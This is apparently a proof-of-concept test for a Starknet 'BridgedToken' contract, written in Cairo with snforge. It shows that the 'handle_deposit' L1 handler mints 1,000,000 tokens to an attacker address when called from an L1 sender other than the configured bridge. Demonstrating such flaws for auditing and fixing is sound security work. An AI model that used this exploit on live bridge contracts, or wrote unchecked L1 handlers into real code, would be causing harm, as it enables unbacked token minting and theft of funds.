use app::{IBridgedTokenDispatcher, IBridgedTokenDispatcherTrait};
use snforge_std::{ContractClassTrait, DeclareResultTrait, L1HandlerTrait, declare};
use starknet::ContractAddress;

#[test]
fn poc_mint_from_any_l1_sender() {
    let bridge: felt252 = 0x1111;
    let (addr, _) = declare("BridgedToken").unwrap().contract_class().deploy(@array![bridge]).unwrap();
    let token = IBridgedTokenDispatcher { contract_address: addr };
    let attacker: ContractAddress = 0xbad.try_into().unwrap();
    let handler = L1HandlerTrait::new(addr, selector!("handle_deposit"));
    let rogue_l1: felt252 = 0x2222;
    handler.execute(rogue_l1, array![attacker.into(), 1000000, 0].span()).unwrap();
    assert(token.balance_of(attacker) == 1000000, 'mint failed');
}
